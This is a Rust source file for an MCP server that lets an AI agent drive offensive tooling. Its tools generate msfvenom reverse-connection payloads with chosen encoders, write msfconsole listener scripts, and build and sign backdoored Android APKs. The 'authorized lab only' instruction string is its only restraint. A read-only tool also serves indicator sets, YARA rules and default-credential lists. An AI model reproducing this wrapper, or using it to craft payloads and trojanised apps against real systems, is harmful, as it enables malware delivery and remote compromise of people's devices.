use std::env;
use std::path::PathBuf;
use std::sync::Arc;

use rmcp::handler::server::wrapper::Parameters;
use rmcp::model::{
    CallToolResult, ContentBlock, ErrorCode, ErrorData, ServerCapabilities, ServerConfig,
};
use rmcp::{tool, tool_handler, tool_router, ServerHandler, ServiceExt};
use schemars::JsonSchema;
use serde::Deserialize;
use serde_json::{json, Value};
use tokio::sync::Semaphore;

use crate::apk::{self, KeystoreRef, Via as ApkVia};
use crate::config::{self, Config, RunContext};
use crate::error::{redact, FatratError};
use crate::listener::{self, ListenerSpec};
use crate::msfvenom::{self, Artifact};
use crate::spec::{self, Lhost, PayloadSpec, RouteId};
use crate::tools;

const INSTRUCTIONS: &str = "authorized lab only; never executes artifacts";
const MAX_CONCURRENT_BUILDS: usize = 2;

pub struct FatratMcpServer {
    sem: Arc<Semaphore>,
}

impl FatratMcpServer {
    pub fn new() -> Self {
        Self::with_slots(Arc::new(Semaphore::new(MAX_CONCURRENT_BUILDS)))
    }

    pub fn with_slots(sem: Arc<Semaphore>) -> Self {
        Self { sem }
    }
}

impl Default for FatratMcpServer {
    fn default() -> Self {
        Self::new()
    }
}

fn make_ctx() -> Result<RunContext, FatratError> {
    let home = config::thetustrat_home()?;
    let mut cfg = Config::load(&home)?;
    if let Some(dir) = env::var_os("THETUSTRAT_OUTPUT_DIR") {
        cfg.output_dir = PathBuf::from(dir);
    }
    RunContext::new(&home, &cfg)
}

fn spec_error(field: &str, value: &str, reason: &str) -> FatratError {
    FatratError::Spec {
        field: field.into(),
        value: value.into(),
        reason: reason.into(),
    }
}

fn to_mcp_error(err: FatratError) -> ErrorData {
    let code = err.code();
    let message = format!("[{code}] {}", redact(&err.to_string()));
    let data = err.to_json();
    if code == "spec" {
        ErrorData::invalid_params(message, Some(data))
    } else {
        ErrorData::new(ErrorCode::INTERNAL_ERROR, message, Some(data))
    }
}

fn ok_json(value: Value) -> Result<CallToolResult, ErrorData> {
    Ok(CallToolResult::success(vec![ContentBlock::text(
        serde_json::to_string_pretty(&value).unwrap_or_else(|_| value.to_string()),
    )]))
}

fn parse_route(name: &str) -> Result<RouteId, FatratError> {
    RouteId::from_name(name).ok_or_else(|| spec_error("/route", name, "unknown route"))
}

fn parse_lhost(s: &str) -> Result<Lhost, FatratError> {
    spec::parse_lhost(s)
}

fn secret(env: &str) -> Result<String, FatratError> {
    crate::secret::env_secret(env)
}

#[derive(Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
struct IocsParams {
    /// Preset name; omit to list the presets this build knows about
    #[serde(default)]
    preset: Option<String>,
    /// What to return: json (the indicator set, default), yara (the rule as text)
    /// or credentials (the default-credential list)
    #[serde(default)]
    format: Option<String>,
}

#[derive(Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
struct DoctorParams {
    check: Option<Vec<String>>,
}

#[derive(Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
struct ListPayloadsParams {}

#[derive(Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
struct GeneratePayloadParams {
    route: String,
    lhost: String,
    lport: u16,
    encoder: Option<String>,
    out: Option<String>,
}

#[derive(Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
struct CreateListenerParams {
    route: String,
    lhost: String,
    lport: u16,
    name: String,
}

#[derive(Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
struct BackdoorApkParams {
    route: String,
    lhost: String,
    lport: u16,
    via: String,
    keystore: PathBuf,
    ks_alias: String,
    store_pass_env: String,
    key_pass_env: Option<String>,
    out: Option<String>,
    /// Required when via=apktool
    input: Option<PathBuf>,
}

fn artifact_value(artifact: &Artifact) -> Value {
    json!({
        "artifact": {
            "path": artifact.path,
            "kind": artifact.kind,
            "bytes": artifact.bytes,
            "sha256": artifact.sha256,
        },
        "argv": artifact.argv,
    })
}

#[tool_router]
impl FatratMcpServer {
    #[tool(
        name = "doctor",
        description = "Check presence, version and permissions of required tools (read-only; never installs or fixes)"
    )]
    async fn doctor_tool(
        &self,
        params: Parameters<DoctorParams>,
    ) -> Result<CallToolResult, ErrorData> {
        let ctx = make_ctx().map_err(to_mcp_error)?;
        let selected = match params.0.check {
            Some(names) => {
                let mut tools = Vec::with_capacity(names.len());
                for name in names {
                    tools.push(tools::find(&name).map_err(to_mcp_error)?.clone());
                }
                tools
            }
            None => tools::all().to_vec(),
        };
        let report = crate::doctor::check(&ctx, &selected).await;
        ok_json(
            serde_json::to_value(report)
                .map_err(|e| to_mcp_error(FatratError::Tool(e.to_string())))?,
        )
    }

    #[tool(
        name = "iocs",
        description = "Known indicator presets: the IOC set, its YARA rule or its default-credential list (read-only)"
    )]
    async fn iocs_tool(&self, params: Parameters<IocsParams>) -> Result<CallToolResult, ErrorData> {
        let Some(name) = params.0.preset else {
            return ok_json(json!({ "presets": crate::iocs::presets() }));
        };
        match params.0.format.as_deref() {
            Some("yara") => Ok(CallToolResult::success(vec![ContentBlock::text(
                crate::iocs::yara(&name).map_err(to_mcp_error)?,
            )])),
            Some("credentials") => {
                let creds = crate::iocs::credentials(&name).map_err(to_mcp_error)?;
                ok_json(json!({ "credentials": creds }))
            }
            Some("json") | None => {
                let set = crate::iocs::preset(&name).map_err(to_mcp_error)?;
                ok_json(
                    serde_json::to_value(set)
                        .map_err(|e| to_mcp_error(FatratError::Tool(e.to_string())))?,
                )
            }
            Some(other) => Err(to_mcp_error(spec_error(
                "/format",
                other,
                "expected json, yara or credentials",
            ))),
        }
    }

    #[tool(
        name = "list_payloads",
        description = "List the closed payload route table"
    )]
    async fn list_payloads_tool(
        &self,
        _params: Parameters<ListPayloadsParams>,
    ) -> Result<CallToolResult, ErrorData> {
        let rows: Vec<Value> = RouteId::ALL
            .iter()
            .map(|route| {
                let table = route.table();
                json!({
                    "route": table.id,
                    "payload": table.payload,
                    "arch": table.arch,
                    "format": table.format,
                    "kind": table.kind,
                })
            })
            .collect();
        ok_json(Value::Array(rows))
    }

    #[tool(
        name = "generate_payload",
        description = "Generate a payload through msfvenom and verify it (max 2 concurrent builds)"
    )]
    async fn generate_payload_tool(
        &self,
        params: Parameters<GeneratePayloadParams>,
    ) -> Result<CallToolResult, ErrorData> {
        let p = params.0;
        let route = parse_route(&p.route).map_err(to_mcp_error)?;
        let lhost = parse_lhost(&p.lhost).map_err(to_mcp_error)?;
        let encoder = match p.encoder {
            Some(ref e) => Some(
                e.parse::<spec::Encoder>()
                    .map_err(|_| spec_error("/encoder", e, "unknown encoder"))
                    .map_err(to_mcp_error)?,
            ),
            None => None,
        };
        let spec = PayloadSpec {
            route,
            lhost,
            lport: p.lport,
            encoder,
            out: p.out,
            injection: None,
            profile: None,
        };
        spec.validate().map_err(to_mcp_error)?;

        let _permit = self
            .sem
            .acquire()
            .await
            .map_err(|e| to_mcp_error(FatratError::Tool(e.to_string())))?;
        let ctx = make_ctx().map_err(to_mcp_error)?;
        let artifact = msfvenom::generate(&ctx, &spec, false)
            .await
            .map_err(to_mcp_error)?;
        ok_json(artifact_value(&artifact))
    }

    #[tool(
        name = "create_listener",
        description = "Write a msfconsole .rc file; never launches msfconsole"
    )]
    async fn create_listener_tool(
        &self,
        params: Parameters<CreateListenerParams>,
    ) -> Result<CallToolResult, ErrorData> {
        let p = params.0;
        let route = parse_route(&p.route).map_err(to_mcp_error)?;
        let lhost = parse_lhost(&p.lhost).map_err(to_mcp_error)?;
        if p.lport == 0 {
            return Err(to_mcp_error(spec_error(
                "/lport",
                "0",
                "port must be in 1..=65535",
            )));
        }
        listener::check_name(&p.name).map_err(to_mcp_error)?;

        let spec = ListenerSpec::new(route, lhost, p.lport, false);
        let ctx = make_ctx().map_err(to_mcp_error)?;
        let artifact = listener::write_rc(&ctx, &spec, &p.name).map_err(to_mcp_error)?;
        ok_json(artifact_value(&artifact))
    }

    #[tool(
        name = "backdoor_apk",
        description = "Build and sign an Android carrier APK ( Flutter route only; apktool route is not wired)"
    )]
    async fn backdoor_apk_tool(
        &self,
        params: Parameters<BackdoorApkParams>,
    ) -> Result<CallToolResult, ErrorData> {
        let p = params.0;
        let route = parse_route(&p.route).map_err(to_mcp_error)?;
        if route != RouteId::AndroidApkRaw {
            return Err(to_mcp_error(spec_error(
                "/route",
                &p.route,
                "only android_apk_raw is supported",
            )));
        }
        let lhost = parse_lhost(&p.lhost).map_err(to_mcp_error)?;
        if p.lport == 0 {
            return Err(to_mcp_error(spec_error(
                "/lport",
                "0",
                "port must be in 1..=65535",
            )));
        }
        let via = match p.via.as_str() {
            "flutter" => ApkVia::Flutter,
            "apktool" => ApkVia::Apktool,
            other => {
                return Err(to_mcp_error(spec_error(
                    "/via",
                    other,
                    "expected flutter or apktool",
                )))
            }
        };

        let store_pass = secret(&p.store_pass_env).map_err(to_mcp_error)?;
        let key_pass = match p.key_pass_env {
            Some(env) => secret(&env).map_err(to_mcp_error)?,
            None => store_pass.clone(),
        };
        let keystore = KeystoreRef {
            path: p.keystore,
            alias: p.ks_alias,
            store_pass,
            key_pass,
        };
        keystore.validate().map_err(to_mcp_error)?;

        let spec = PayloadSpec {
            route: RouteId::AndroidApkRaw,
            lhost,
            lport: p.lport,
            encoder: None,
            out: p.out,
            injection: None,
            profile: None,
        };

        let _permit = self
            .sem
            .acquire()
            .await
            .map_err(|e| to_mcp_error(FatratError::Tool(e.to_string())))?;
        let ctx = make_ctx().map_err(to_mcp_error)?;
        let artifact =
            apk::build_carrier_with_input(&ctx, &spec, via, keystore, p.input.as_deref())
                .await
                .map_err(to_mcp_error)?;
        ok_json(artifact_value(&artifact))
    }
}

#[tool_handler]
impl ServerHandler for FatratMcpServer {
    fn get_info(&self) -> ServerConfig {
        ServerConfig::new(ServerCapabilities::builder().enable_tools().build())
            .with_instructions(INSTRUCTIONS)
    }
}

pub async fn serve() -> Result<(), FatratError> {
    let running = FatratMcpServer::new()
        .serve(rmcp::transport::stdio())
        .await
        .map_err(|e| FatratError::Tool(format!("mcp initialize: {e}")))?;
    running
        .waiting()
        .await
        .map_err(|e| FatratError::Tool(format!("mcp run: {e}")))?;
    Ok(())
}
